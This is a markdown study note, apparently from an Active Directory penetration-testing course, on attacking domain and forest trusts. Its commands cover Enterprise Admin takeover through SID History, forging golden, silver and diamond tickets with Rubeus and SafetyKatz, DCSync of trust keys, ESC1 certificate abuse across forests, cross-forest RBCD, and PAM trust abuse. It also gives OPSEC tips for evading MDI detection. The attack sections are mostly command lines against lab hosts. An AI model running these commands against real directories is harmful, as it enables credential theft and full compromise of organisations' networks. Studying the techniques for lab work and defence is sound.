# 🌐 Active Directory – Trust Attacks (Cross-Domain & Cross-Forest)

> 📝 Notes on attacking across trusts: from **Child to Forest Root** (Enterprise Admin), across **External / Forest trusts** (SID Filtering and how to deal with it), **Cross-Forest RBCD**, **Foreign Security Principals**, **PAM Trust**, the **Trust Account**, and **Trust Transitivity**. Every technique comes with the idea in pictures, the commands and OPSEC.
> ⚠️ For use in labs and authorized tests only.
> 💡 Diagrams written in `mermaid`: in Notion, click the block and choose **Preview**. Trust types, their direction and their enumeration are in the **AD-Enumeration-Cheatsheet** note.

## 🔑 OPSEC key

| Symbol | Meaning |
|---|---|
| 🟢 | Quiet: hard to detect |
| 🟡 | Medium: may get logged |
| 🔴 | Loud: easily detected (MDI / SIEM) |

---

# 🧭 0. The big picture

| Trust type | SID Filtering? | Attack | Result |
|---|---|---|---|
| **Parent-Child / Tree-Root** (inside the forest) | ❌ No | Trust key or krbtgt + **SID History (519)** | **Enterprise Admin** on the whole forest |
| **External** | ✅ Yes (RID < 1000 is removed) | Trust key → referral TGT | **Explicitly shared** resources only |
| **Forest** (without SID history) | ✅ Yes | Trust key, RBCD, FSPs, ACLs | Depends on the rights available |
| **Forest + SID History enabled** | ⚠️ Partial (RID ≥ 1000 passes) | Trust key + the SID of a group with **RID > 1000** | That group's privileges in the other forest |
| **PAM Trust** (Bastion ↔ Production) | — | Shadow Principals | **EA/DA on Production** |

> 💡 **The golden rule:** the **forest** is the security boundary, not the domain. Any DA in any child domain = **EA on the whole forest** (this is "working as intended", not a misconfiguration).

---

# 🧱 The basics: Direction, Transitivity, Types and the Trust Key

## TDO (Trusted Domain Object)

📌 Every trust is stored in AD as a **Trusted Domain Object** (`objectClass=trustedDomain`) under `CN=System` in the domain. The TDO holds the trust's type, direction and **`trustAttributes`** (transitivity, SID filtering, delegation...), in other words everything that decides how the DCs trust each other.

```powershell
Get-ADTrust -Filter * | select Source,Target,Direction,TrustAttributes,ForestTransitive,IntraForest,DisallowTransivity,SelectiveAuthentication,SIDFilteringForestAware,SIDFilteringQuarantined,TGTDelegation   # AD Module
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -Properties * | select name,trustDirection,trustAttributes,objectGUID
Get-DomainTrust ; Get-ForestTrust                                                       # PowerView
nltest /domain_trusts /all_trusts /v                                                    # native
```

## Trust direction ≠ access direction

| Term | Meaning |
|---|---|
| **Trusting domain** (Resource domain) | The domain that trusts → it has the resources, and sees the trust as **Outbound** |
| **Trusted domain** (Account domain) | The domain that is trusted → its users can reach the other one, and it sees the trust as **Inbound** |
| **Bidirectional** | Really **2 trusts** (one in each direction), with each domain both trusting and trusted |

📌 **Explanation:** when attacking, what matters is the **access direction**, not the trust direction (harmj0y). If `A` trusts `B`: from `A` the trust appears **Outbound**, from `B` it appears **Inbound**, and access goes from `B` to `A`.

## Transitivity

![Your transitivity sketch](../images/trust-transitivity-sketch.png)
*Your sketch: (1) if `A → B` is non-transitive, `A` cannot reach `C` even if `B ↔ C` (X). (2) and (3) when the trusts are transitive, access passes through `B` in the directions the trusts allow.*

- **Non-transitive:** used by **the two parties only**; a third domain that has a trust with one of them cannot pass through.
- **Transitive:** acts as a **bridge** for any domain connected to it.
- ⚠️ **(dirkjanm)** transitivity works **inside the forest only**. A **forest trust** itself does not chain: if `A ↔ B` and `B ↔ C` (forest trusts), then **`A` cannot reach `C`**. The other forest only accepts the SIDs in `msDS-TrustForestTrustInfo` (updated every ~24 hours).
- 🔬 **CVE-2020-0665 (dirkjanm):** a vulnerability that used to get past this non-transitivity (a fake domain SID in the trust info → local admin on a server in the other forest). It was closed in **February 2020**: machines now reject SIDs local to their own domain inside the ticket (Event **4675**).

## Trust types

| Type | Where | Direction | Transitive? | How it is created | SID Filtering by default |
|---|---|---|---|---|---|
| **Parent-Child** | Same forest / tree | ↔ | ✅ | Automatically | ❌ (inside the forest) |
| **Tree-Root** | Same forest, a new tree | ↔ | ✅ | Automatically | ❌ |
| **Shortcut** (cross-link) | Same forest | → or ↔ | ✅ | By hand (shortens referrals) | ❌ |
| **Forest** | Between the root domains of forests | → or ↔ | ✅ Between the two forests only | By hand | ✅ |
| **External** | A specific domain outside the forest | → or ↔ | ❌ | By hand | ✅ (quarantine) |
| **Realm** (MIT) | A non-Windows Kerberos realm | → or ↔ | Depends on the setup | By hand | — |

## The Trust Key and the trust account

![Trust accounts in a two-way trust](../images/diag-trust-keys-accounts.png)
*Each domain has a **TDO** for the other domain and a **trust account** named **the other domain's NetBIOS name + `$`**: in `sevenkingdoms.local` you find **`ESSOS$`**, and in `essos.local` you find **`SEVENKINGDOMS$`**. That account's "password" (NT hash) = **the trust key**.*

- The **trust key** is created with the trust and encrypts the **inter-realm (referral) TGTs** that pass between the two domains.
- Each direction has an **[In]** and an **[Out]** key. For the first **30 days** both have the same password (the same RC4), after which they differ, and AES keys use a different salt for each direction (dirkjanm).
- `lsadump::trust /patch` shows you the [In] and the [Out], while DCSync on the TDO by GUID or on the `$` account returns the keys of one side only → use the right key for the direction you are forging.
- The trust account is treated in the other domain as an ordinary **Domain User** (section 7️⃣), and can add up to **10 machines** (section 4️⃣).

```powershell
SafetyKatz.exe "lsadump::trust /patch" "exit"                                    # on the DC: [In] and [Out] for every trust
SafetyKatz.exe "lsadump::dcsync /user:dcorp\mcorp$" "exit"                        # the trust account
Get-ADReplAccount -SamAccountName eu$ -Server us-dc                              # DSInternals
```

## `trustAttributes` (MS-ADTS)

| Flag | Value | Meaning | In `Get-ADTrust` |
|---|---|---|---|
| `NON_TRANSITIVE` | `0x1` | The trust is not transitive (External / Realm) | `DisallowTransivity` |
| `UPLEVEL_ONLY` | `0x2` | Windows 2000 and newer only | `UplevelOnly` |
| `QUARANTINED_DOMAIN` | `0x4` | The domain is in quarantine → strict SID Filtering | `SIDFilteringQuarantined` |
| `FOREST_TRANSITIVE` | `0x8` | A forest trust between root domains | `ForestTransitive` |
| `CROSS_ORGANIZATION` | `0x10` | A trust with another organization → **Selective Authentication** | `SelectiveAuthentication` |
| `WITHIN_FOREST` | `0x20` | The other domain is in the same forest | `IntraForest` |
| `TREAT_AS_EXTERNAL` | `0x40` | The forest trust is treated as external for SID filtering → **SID History allowed (RID ≥ 1000)** | `SIDFilteringForestAware` |
| `USES_RC4_ENCRYPTION` | `0x80` | A Realm (MIT) trust uses RC4 | `UsesRC4Encryption` |
| `USES_AES_KEYS` | `0x100` | TGTs across the trust use AES | `UsesAESKeys` |
| `CROSS_ORGANIZATION_NO_TGT_DELEGATION` | `0x200` | Tickets across the trust **cannot** be delegated | — |
| `PIM_TRUST` | `0x400` | With `0x40` → **PAM trust**: even privileged SIDs pass | — |
| `CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION` | `0x800` | Tickets across the trust **may** be delegated (after KB4490425) | — |
| `DISABLE_AUTH_TARGET_VALIDATION` | `0x1000` | Turns off domain name validation in NTLM pass-through | — |

📌 **Explanation:** the values come from MS-ADTS. The mapping to `Get-ADTrust` property names is not stated explicitly in Microsoft's docs (I left `TGTDelegation` in particular blank because I am not sure which bit it reads, so look at `0x200` / `0x800` in `TrustAttributes` itself), but the evidence is clear: the PAM trust in the labofapenetrationtester blog shows `TrustAttributes = 1096` = `0x400 + 0x40 + 0x8` together with `SIDFilteringForestAware = True` and `ForestTransitive = True`. The course itself says: **`SIDFilteringForestAware = True` means SID History is allowed across the forest trust**.

> 🧪 **Worked example: read any trust in 30 seconds**
> `Get-ADTrust -Filter *` → for each trust look at: **Direction** (who can reach whom) → **IntraForest** (True = inside the forest → SID History works → child = root) → **ForestTransitive / DisallowTransivity** (forest or external) → **SIDFilteringForestAware** (True = groups with RID ≥ 1000 can be injected) → **SIDFilteringQuarantined** (True = strict) → **SelectiveAuthentication** (True = "Allowed to authenticate" is required) → **does TrustAttributes contain `0x800`?** (TGT delegation is open across the trust → Unconstrained + coercion across the forest is possible).

---

# 1️⃣ Kerberos across trusts (Referral / Inter-realm TGT)

📌 **The idea:** the Parent DC trusts the referral TGT **because it is encrypted with the trust key**, exactly like the Golden Ticket idea. Whoever holds the **trust key** can forge a referral TGT **with any contents** (including SID History).

> 🧪 **Worked example: see the referral with your own eyes**
> As `studentx` in `dollarcorp`: `dir \\mcorp-dc.moneycorp.local\SYSVOL` → then `klist` shows 3 tickets: `krbtgt/DOLLARCORP.MONEYCORP.LOCAL` (your TGT), `krbtgt/MONEYCORP.LOCAL` (the **inter-realm referral TGT** your DC gave you, encrypted with the trust key), and `cifs/mcorp-dc.moneycorp.local` (from the root DC). That second ticket is the one we forge in trust key attacks.

---

# 2️⃣ Child → Parent (Forest Root): Enterprise Admin

## The idea: SID History

**`sIDHistory`** is a user attribute made for migration: when a user moves from one domain to another they get a new SID and the old SID is placed in `sIDHistory` → so they keep their old permissions. The PAC inside the ticket carries these SIDs (the **ExtraSids** field).

🎯 **Abuse:** we forge a ticket containing **`/sids:<SID of Enterprise Admins (RID 519) in the root>`** → the root DC sees us as **Enterprise Admin**. Inside the forest there is **no SID Filtering** → the SID passes. Two methods:

## 2.1 Trust Key (Trust Tickets)

**1) Extract the trust key** (the **[In]** key from the child to the parent):

```text
SafetyKatz.exe "lsadump::trust /patch" "exit"                       # on the child DC
SafetyKatz.exe "lsadump::dcsync /user:dcorp\mcorp$" "exit"           # the trust account = the parent's name + $
SafetyKatz.exe "lsadump::lsa /patch" "exit"
```

```powershell
# or: the Trusted Domain Object (TDO) + DCSync by GUID
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' | select name,objectguid
SafetyKatz.exe "lsadump::dcsync /guid:{<objectguid>}" "exit"
```

**2) Forge the referral TGT and use it:**

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

```powershell
Rubeus.exe silver /service:krbtgt/<PARENT.DOMAIN> /aes256:<trust key> /sid:<child domain SID> /sids:<parent SID>-519 /ldap /user:Administrator /nowrap
Rubeus.exe asktgs /service:http/mcorp-dc.MONEYCORP.LOCAL /dc:mcorp-dc.MONEYCORP.LOCAL /ptt /ticket:<FORGED TICKET>
winrs -r:mcorp-dc.moneycorp.local cmd
```

| Option | Meaning |
|---|---|
| `silver` | We forge a "TGS" for the service `krbtgt/<the other domain>` = the referral TGT |
| `/rc4` or `/aes256` | The **trust's** hash / key |
| `/sid` | The SID of the **current** domain (the child) |
| `/sids` | The SID of the **Enterprise Admins** group in the parent (`<parent SID>-519`) |
| `/ldap` | Fetches the PAC data from the current domain's DC (so the ticket looks real) |
| `/user` | The user the ticket is made for |

## 2.2 The child's krbtgt (the easiest)

```powershell
# Golden ticket + SID History for Enterprise Admins
Rubeus.exe golden /user:Administrator /id:500 /domain:us.techcorp.local /sid:<child SID> /groups:513 /sids:<root SID>-519 /aes256:<child krbtgt AES> /ptt
SafetyKatz.exe "kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:<child SID> /sids:<root SID>-519 /krbtgt:<child krbtgt NTLM> /ptt" "exit"
```

📌 **Quieter (OPSEC): impersonate the DC itself:**

```powershell
# the user = the DC account, and the SIDs = Domain Controllers (516) in the root + Enterprise Domain Controllers (S-1-5-9)
Rubeus.exe golden /user:dcorp-dc$ /id:1000 /domain:dollarcorp.moneycorp.local /sid:<child SID> /groups:513 /sids:<root SID>-516,S-1-5-9 /aes256:<child krbtgt AES> /dc:DCORP-DC.dollarcorp.moneycorp.local /ptt
SafetyKatz.exe "lsadump::dcsync /user:mcorp\krbtgt /domain:moneycorp.local" "exit"

# or a Diamond ticket with the same SIDs (the quietest – a real, modified ticket)
Rubeus.exe diamond /krbkey:<child krbtgt AES> /tgtdeleg /enctype:aes /ticketuser:dcorp-dc$ /ticketuserid:1000 /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /sids:<root SID>-516,S-1-5-9 /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

📌 **Why is it quieter?** A DC account performing **replication** with the root DC is **perfectly normal** → DCSync from a "DC" is not abnormal. But an Administrator from the child running DCSync on the root = an obvious alert. Diamond also avoids the look of a forged ticket on both the child DC and the root DC.

🕵️ **OPSEC:** 🔴 A ticket with SID History for **519** coming from a child domain is detected by MDI ("Suspicious SID History"). The **DC identity (516 + S-1-5-9)** version and the **Diamond** are much quieter.

## 2.3 Without the trust key or krbtgt: Unconstrained Delegation

If you have an **Unconstrained Delegation** server in the child, you can force **the root DC** to authenticate to it (Printer Bug) and take its TGT → DCSync on the root. Details are in the **AD-Kerberos-Delegation** note.

---

# 3️⃣ External Trusts and Forest Trusts: SID Filtering

## 3.1 The Trust Key across an External Trust

```powershell
SafetyKatz.exe "lsadump::trust /patch" "exit"         # on the DC that holds the external trust
Rubeus.exe silver /service:krbtgt/<CURRENT or TARGET realm> /rc4:<trust key> /sid:<current domain SID> /ldap /user:Administrator /nowrap
Rubeus.exe asktgs /service:cifs/eurocorp-dc.eurocorp.LOCAL /dc:eurocorp-dc.eurocorp.LOCAL /ptt /ticket:<FORGED TICKET>
dir \\eurocorp-dc.eurocorp.local\SharedwithDCorp\
```

## 3.2 SID Filtering and its gap (RID > 1000)

📌 **The idea:** **SID Filtering** removes **high-privilege** SIDs from the SID History of any TGT crossing **the forest boundary** → you cannot become Enterprise Admin in the other forest with the trick above.

⚠️ **The gap (from the MS-PAC table):** SIDs of the form `S-1-5-21-<Domain>-R` with **R ≥ 1000** (manually created users and groups) are **not filtered** on domain and **external** trust boundaries. So if the trust is **external**, or a **forest trust with SID History enabled** (`/enablesidhistory:yes`, shown as **`SIDFilteringForestAware = True`**), you can inject the SID of a **group with RID > 1000** in the other forest and take its privileges.

![SID Filtering – what passes](../images/diag-trust-sid-filtering.png)
*Whether the ExtraSids in the ticket pass depends on the trust type: **inside the forest** there is no filtering (unless Quarantined) → **a default Forest trust** is strict → **Forest trust + SID History** (`SIDFilteringForestAware`) lets groups with **RID ≥ 1000** through → **a PAM trust** lets even EA through → **External** removes the high SIDs.*

| `IntraForest` | `SIDFilteringForestAware` | `SIDFilteringQuarantined` | What it means | Attack |
|---|---|---|---|---|
| True | — | False | Inside the forest, no filtering | `/sids:<root>-519` → **EA** (section 2️⃣) |
| True | — | True | Manual quarantine (rare) | Foreign SIDs are removed |
| False | False | False | A default forest trust | Access as yourself only + ACLs / FSPs |
| False | True | False | forest trust + `/enablesidhistory:yes` | A group with **RID ≥ 1000** in `/sids` (EUAdmins 1106) |
| False | True + `PIM_TRUST` | False | PAM trust | Shadow Principal → **EA** in production (section 6️⃣) |
| False | False | True | external trust (quarantine) | Access as yourself only |

```powershell
Get-ADTrust -Filter *                                     # SIDFilteringForestAware = True → SID History enabled
Get-ADGroup -Filter 'SID -ge "S-1-5-21-<target domain>-1000"' -Server euvendor.local   # groups with RID >= 1000

Rubeus.exe silver /user:Administrator /ldap /service:krbtgt/eu.local /aes256:<trust key> /sids:<euvendor SID>-1106 /nowrap   # 1106 = EUAdmins
Rubeus.exe asktgs /service:host/euvendor-net.euvendor.local /dc:euvendor-dc.euvendor.local /ptt /ticket:<ticket>
winrs -r:euvendor-net.euvendor.local cmd
```

🕵️ **OPSEC:** 🟡 A forged referral TGT looks normal to the other DC. MDI may detect an unusual SID History.

## 3.3 AD CS across the forest

[![GitHub](https://img.shields.io/badge/GitHub-ly4k%2FCertipy-181717?logo=github)](https://github.com/ly4k/Certipy)

📌 **The idea:** AD CS can be configured for **cross-forest enrollment**: one forest holds the PKI (the resource forest) and the other forests (account forests) trust its CA. It is used in company mergers, a central PKI for several forests, or access for vendors and partners. Setup steps:
- A resource forest + a **bidirectional trust** with the account forests.
- Enable **LDAP referral** on the enterprise CAs.
- Add the CA's machine account to the **Cert Publishers** group in each account forest.
- Publish the root CA certificate in the account forests.
- Synchronize the templates and other PKI objects with **PKISync**.

🎯 **Abuse:** if your forest's CA is **trusted** in another forest, and there is a weak template (ESC1 = **EnrolleeSuppliesSubject**) you can enroll in → you request a certificate with the UPN of **the other forest's admin** → PKINIT there → **EA in the other forest**.

![Cross-Forest AD CS](../images/diag-crossforest-adcs.png)
*(1) Our CA (`TECHCORP-DC-CA`) is published in `usvendor`'s `Enrollment Services` → (2) the SID of the Administrator there → (3-4) a certificate from a weak template with UPN `administrator@usvendor.local` → (5-6) PKINIT on `usvendor-dc` → TGT + NT hash.*

```powershell
# 1) the CAs that usvendor.local trusts
Get-ADObject -SearchBase "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=usvendor,DC=local" -Filter * -Server usvendor.local
```

```bash
# 2) the Administrator's SID in the other forest (with the pawadmin ticket – ccache)
export KRB5CCNAME=/mnt/c/AD/Tools/pawadmin@US.TECHCORP.LOCAL.ccache
certipy account -k -u pawadmin@us.techcorp.local -user administrator -target usvendor-dc.usvendor.local read
# 3) a certificate with the usvendor admin's UPN from a weak template on our CA (+ the SID for strong mapping)
certipy req -k -u pawadmin@us.techcorp.local -ca TECHCORP-DC-CA -target techcorp-dc.techcorp.local -template <WEAK_TEMPLATE> -upn administrator@usvendor.local -sid <usvendor Administrator SID>
# 4) PKINIT on the other forest's DC → TGT + NT hash
certipy auth -pfx administrator.pfx -dc-ip <usvendor-dc IP>
```

📌 **Explanation:**
- `pawadmin` has **enrollment rights** on the template, and the template has **EnrolleeSuppliesSubject** → you can write any UPN (ESC1).
- `-sid` puts the SID into the certificate for **strong certificate mapping** (KB5014754) on updated DCs.

🕵️ **OPSEC:** 🟡 The certificate request is logged on the CA (Event 4886/4887) with a UPN different from the requester, which is obvious to anyone reviewing the issued certificates. PKINIT = 4768 with pre-auth type 16.

---

# 4️⃣ Cross-Forest RBCD

[![GitHub](https://img.shields.io/badge/GitHub-Kevin--Robertson%2FPowermad-181717?logo=github)](https://github.com/Kevin-Robertson/Powermad)
[![GitHub](https://img.shields.io/badge/GitHub-MichaelGrafnetter%2FDSInternals-181717?logo=github)](https://github.com/MichaelGrafnetter/DSInternals)

📌 **The idea:** RBCD works across a forest trust. And the best part: **the trust account** (`EU$`, for example) is treated in the other forest as a **Domain User** → it can add up to **10 machines** (MachineAccountQuota).

![Cross-Forest RBCD](../images/diag-cross-forest-rbcd.png)
*(1) ACEs in `eu.local` for your SID → `fileadmin` has Write on `eu-file` → (2) DCSync the trust account `eu$` → (3) a TGT with it (Domain User in `eu.local`) → a new machine through the MAQ → (4) RBCD on `eu-file` → (5-7) S4U against `eu-dc` → administrator on `eu-file`.*

```powershell
# 1) look for your ACLs in the other forest by SID (the name will not resolve across the trust)
Get-DomainObjectAcl -Domain eu.local -ResolveGUIDs | ?{$_.SecurityIdentifier -match '<your user SID>'}

# 2) the trust account's keys (DCSync from your own domain)
Get-ADReplAccount -SamAccountName eu$ -Server us-dc

# 3) with it, create a new machine in eu.local (Powermad – follow their machine naming style)
Rubeus.exe asktgt /user:eu$ /aes256:<eu$ AES256> /domain:eu.local /opsec /ptt        # a TGT for the trust account = Domain User in eu.local
. C:\AD\Tools\Powermad\Powermad.ps1
New-MachineAccount -Domain eu.local -MachineAccount eu-wkstnX -Password $(ConvertTo-SecureString '<machine password>' -AsPlainText -Force) -Verbose

# 4) configure RBCD on the target for the new machine (from a session with the ticket of fileadmin, who has Write on eu-file)
Set-ADComputer -Identity eu-file -Server eu.local -PrincipalsAllowedToDelegateToAccount 'eu-wkstnX$'

# 5) the new machine's key → a TGT for it
Rubeus.exe hash /user:eu-wkstnX$ /password:<machine password> /domain:eu.local
Rubeus.exe asktgt /user:eu-wkstnX$ /aes256:<eu-wkstnX$ AES256> /domain:eu.local /opsec /force /outfile:C:\AD\Tools\eu-wkstnX.kirbi

# 6) S4U across the forest → log on
Rubeus.exe s4u /user:eu-wkstnX$ /domain:eu.local /msdsspn:cifs/eu-file.eu.local /impersonateuser:administrator /altservice:http,host,cifs /dc:eu-dc.eu.local /ptt /ticket:C:\AD\Tools\eu-wkstnX.kirbi
klist
winrs -r:eu-file.eu.local cmd
```

📌 **Explanation:**
- `asktgt /user:eu$`: the trust account's AES key came from `Get-ADReplAccount` (step 2) → a ticket as a Domain User in eu.local.
- `Rubeus hash`: converts the machine password you chose to AES256 so the `asktgt` uses AES (quieter than RC4).
- `/altservice:http,host,cifs`: from the same ticket you get CIFS (files), HTTP (WinRM) and HOST.
- 💡 **A naming example:** a trust between `Test.local ⇄ Corp.local` → in `Test.local` you find the account **`CORP$`**, and in `Corp.local` the account **`TEST$`**. That `TEST$` account inside Corp.local = an ordinary user that can add 10 machines.

📌 **Why a new machine instead of ours?** The course says Rubeus **fails at s4u across forests** if you use a machine from your own forest → the machine must be **in the target forest**.

🕵️ **OPSEC:** 🔴 Creating a computer account (Powermad) is **not OPSEC safe** (Event 4741), as the course itself says.

---

# 5️⃣ Foreign Security Principals (FSPs) and ACLs across the forest

📌 **The idea:**
- An **FSP** = represents a principal from **another forest** (or special identities such as Authenticated Users). **Only the SID** is stored, in the **ForeignSecurityPrincipals** container, and it is resolved through the trust.
- FSPs let you add outside principals to **Domain Local groups** → so they can reach resources.
- They are often forgotten, misconfigured or hard to clean up → **an opportunity**.
- **ACLs:** a principal from another forest may be granted rights **directly in an ACL** → this does **not appear** in the FSP container (which is only filled when the principal is added to a group).

## 5.0 Background you need: group types and scopes

📌 **A group** is an object that collects users, computers and other groups so you can give them permissions, delegate administrative tasks or build email lists. There are **two types**:
- **Security group:** grants permissions (a security principal that can appear in a DACL). This is the one that matters in attacks.
- **Distribution group:** email lists (Exchange / Outlook) only; it **cannot** grant permissions.

| Scope | Where members come from | Where its permissions apply | The idea |
|---|---|---|---|
| **Global** | Its own domain **only** | Any domain in the forest or trusted | **"Who"** the user is (department / role): `Finance_Users` |
| **Domain Local** | **Any domain** + **trusted forests** (as FSPs) | Its own domain only | **"What it can reach"** (resource): `FileServer_Finance_Read` |
| **Universal** | Any domain in **the same forest** | Any domain in the forest | Collects Global groups from different domains (stored in the GC) |

![AGDLP / AGUDLP](../images/diag-agdlp.png)
*The **AGDLP** model: **A**ccount → **G**lobal (who) → **D**omain **L**ocal (what it can reach) → **P**ermission. With more than one domain, **AGUDLP**: a Global from each domain → **U**niversal → Domain Local. 🎯 For the attacker: a principal from **another forest** can only be placed in a **Domain Local** group (including Builtin ones such as `Administrators`) → look there.*

![Converting the scope](../images/group-scope-conversion.png)
*Converting the scope: **Global → Universal** if it is not a member of another Global, **Universal → Global** if it has no Universal members, **Domain Local → Universal** if it has no Domain Local members, **Universal → Domain Local** is always allowed, and **Global ↔ Domain Local** directly is not allowed (go through Universal).*

```powershell
Get-ADGroup -Filter * -Properties GroupScope,GroupCategory | select Name,GroupScope,GroupCategory          # AD Module
Get-DomainGroup -Properties samaccountname,grouptype                                                       # PowerView
Get-ADGroup -Filter {GroupScope -eq "DomainLocal"} | select Name                                        # where FSPs may be
```

## 5.1 FSPs and external ACLs

![Foreign Security Principals](../images/diag-fsp.png)
*A principal from another forest gets access in two ways: **membership in a Domain Local group** (an FSP object is created for it in `CN=ForeignSecurityPrincipals`) or **an ACE directly in an ACL** (no FSP object → you have to search by SID).*

```powershell
# FSPs
Find-ForeignGroup -Verbose                      # PowerView
Find-ForeignUser -Verbose
Get-ADObject -Filter {objectClass -eq "foreignSecurityPrincipal"}     # AD Module

# ACLs for outside principals
Find-InterestingDomainAcl -Domain dbvendor.local
```

### Enumerating FSPs in detail

```powershell
# 1) the trust and its direction (from db.local)
Get-ADTrust -Filter * | select Source,Target,TGTDelegation,TrustAttributes,Direction,DisallowTransivity,ForestTransitive,IntraForest,SelectiveAuthentication,SIDFilteringForestAware,SIDFilteringQuarantined
# 2) the other domain's SID (to recognize its FSPs)
Get-ADDomain -Server dbvendor.local | select DomainSID
# 3) every FSP in db.local
Get-ADObject -Filter {objectClass -eq "foreignSecurityPrincipal"} | select -Expand DistinguishedName
# 4) who owns this SID in dbvendor?
Get-ADUser -Server dbvendor.local -Identity S-1-5-21-<dbvendor>-5104
# 5) which of our groups is this FSP a member of?
$fsp = 'CN=S-1-5-21-<dbvendor>-5104,CN=ForeignSecurityPrincipals,DC=db,DC=local'
Get-ADGroup -LDAPFilter "(member=$fsp)" | select Name,DistinguishedName,GroupScope,GroupCategory
# PowerView: every group with outside members
Find-ForeignGroup -Verbose
```

📌 **Explanation:** FSPs should be reviewed and removed when not needed, because they may be highly privileged without anyone noticing (accounts from another forest with rights in yours).

---

# 6️⃣ PAM Trust (Bastion / Red Forest)

📌 **The idea:** a **PAM trust** is created between a **Bastion forest** (Red Forest) and the **Production forest** it manages. It allows managing production **with high privileges but without production credentials**, through **Shadow Principals** in the bastion that are **tied to the SIDs of the DA / EA groups in production**. If you compromise the bastion or a member of a Shadow Principal → **all of production**.

![PAM Trust – Shadow Principals](../images/diag-pam-trust.png)
*(1) A trust with `ForestTransitive` and without `SIDFilteringQuarantined` = PAM → (2) `msDS-ShadowPrincipalSid` = the SID of Enterprise Admins in production → (3) a member of the shadow principal → (4-5) `Enter-PSSession` on `production-dc` = **EA in production**.*

📌 **The full picture (Microsoft + labofapenetrationtester):**
- You have ordinary **Production / User forests**, and an isolated **Bastion (Red / Administration) forest** holding the admins and sensitive assets. **PAM** was introduced in **Server 2016** to reduce credential theft (PtH and phishing).
- You want to manage production **without**: modifying the Administrators group there, changing ACLs there, or having admins perform an **interactive logon** on production machines (so their credentials are never exposed).
- The solution: **Shadow Security Principals**: objects of class `msDS-ShadowPrincipal` in `CN=Shadow Principal Configuration,CN=Services,CN=Configuration` in the **bastion**, each containing:

| Attribute | Meaning |
|---|---|
| `Name` | The Shadow Principal's name |
| `member` | The **bastion** users tied to it |
| `msDS-ShadowPrincipalSid` | The SID it represents in **production** (for example Enterprise Admins `-519`) |

- **Temporary Group Membership:** a membership with a **TTL**; when it expires, the user's TGT stops working.
- The PAM trust is **one-way** (production trusts the bastion), and it has **`/EnableSIDHistory:yes`** (allows injecting production SIDs into bastion tickets) and **`/EnablePIMTrust:yes`** (allows even high SIDs such as EA → it goes past the automatic SID filtering). From the bastion's side you see `ForestTransitive = True` and `SIDFilteringQuarantined = False`.

```powershell
# from techcorp-dc: the trusts + do I have access to the bastion?
Get-ADTrust -Filter *
Get-ADObject -Filter {objectClass -eq "foreignSecurityPrincipal"} -Server bastion.local

# on bastion-dc: is there a PAM trust? (ForestTransitive + not Quarantined)
$bastiondc = New-PSSession bastion-dc.bastion.local
Invoke-Command -ScriptBlock {Get-ADTrust -Filter {(ForestTransitive -eq $True) -and (SIDFilteringQuarantined -eq $False)}} -Session $bastiondc

# who are the members of the Shadow Principals?
Invoke-Command -ScriptBlock {Get-ADObject -SearchBase ("CN=Shadow Principal Configuration,CN=Services," + (Get-ADRootDSE).configurationNamingContext) -Filter * -Properties * | select Name,member,msDS-ShadowPrincipalSid | fl} -Session $bastiondc

# as a member of the Shadow Principal: log on to production directly
Enter-PSSession 192.168.102.1 -Authentication NegotiateWithImplicitCredential
```

```powershell
# as a member of the Shadow Principal (the bastion's Administrator): a TGT in a new process
Rubeus.exe asktgt /domain:bastion.local /user:administrator /aes256:<AES256> /dc:bastion-dc.bastion.local /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
ls \\production-dc.production.local\C$
# the lab method (if the trust does not support AES): TrustedHosts → then Enter-PSSession with the IP and NegotiateWithImplicitCredential (above)
Set-Item WSMan:\localhost\Client\TrustedHosts * -Force
```

📌 **Explanation:**
- PowerShell Remoting and WMI work with **implicit credentials**. **RDP** needs explicit credentials.
- **Persistence (labofapenetrationtester):** add a user to the Shadow Principal's `member`, or give a user just **Read Members + Write Members** on the object (quieter).
- **Detection:** the bastion has **no default logging** for changes to Shadow Principal membership or their ACLs. In production you only see 4624, 4672 and 4634, and they look like ordinary administration.

---

# 7️⃣ Trusting → Trusted with the trust account (the reverse direction)

📌 **The idea:** the trust account of the **trusting** domain (for example `PRODUCTION$`) is **a member of Domain Users** in the **trusted** domain, and this is the **default configuration**. So with the trust key you can get **a TGT as a Domain User** in the other forest, **against the normal access direction**.

**A Domain User in the other forest can:** enumerate, create DNS records, add machines to the domain, abuse weak certificate templates, Kerberoast / AS-REP Roast...

![Trusting → Trusted with the trust account](../images/diag-trust-account.png)
*(1) `lsadump::trust /patch` on the trusting DC → the [Out] key → (2-3) a TGT as `PRODUCTION$` in `bastion.local` (a member of Domain Users) → (4) everything a domain user can do: enumeration, SYSVOL, DNS, Kerberoast and templates.*

```powershell
SafetyKatz.exe "lsadump::trust /patch" "exit"       # on production-dc: the [Out] key for bastion
Rubeus.exe asktgt /user:PRODUCTION$ /domain:BASTION.LOCAL /aes256:<aes256 key> /dc:Bastion-DC.BASTION.LOCAL /ptt
ls \\bastion-dc.bastion.local\SYSVOL
```

---

# 8️⃣ Abusing Trust Transitivity

📌 **The idea:** a **bidirectional non-transitive external trust** should not let `eu.local` reach `techcorp.local` (the root). But referral TGTs are encrypted with trust keys that exist on the DCs of both sides → you can "**land**" in `us.techcorp.local` as a service (service realm) and get **a local TGT** there, then use it for the second trust (child ↔ root – transitive).

```powershell
# 1) a TGT for eu\administrator
Rubeus.exe asktgt /user:Administrator /domain:eu.local /aes256:<AES> /nowrap
# 2) a referral TGT for us.techcorp.local (the external trust)
Rubeus.exe asktgs /service:krbtgt/us.techcorp.local /dc:eu-dc.eu.local /nowrap /ticket:<TGT>
# 3) a "local" TGT in us.techcorp.local (service realm = us.techcorp.local)
Rubeus.exe asktgs /service:krbtgt/us.techcorp.local /dc:us-dc.us.techcorp.local /targetdomain:us.techcorp.local /nowrap /ticket:<referral TGT>
# 4) a referral TGT for techcorp.local (child → root)
Rubeus.exe asktgs /service:krbtgt/techcorp.local /dc:us-dc.us.techcorp.local /targetdomain:us.techcorp.local /nowrap /ticket:<local TGT>
# 5) a TGS for any service in the root
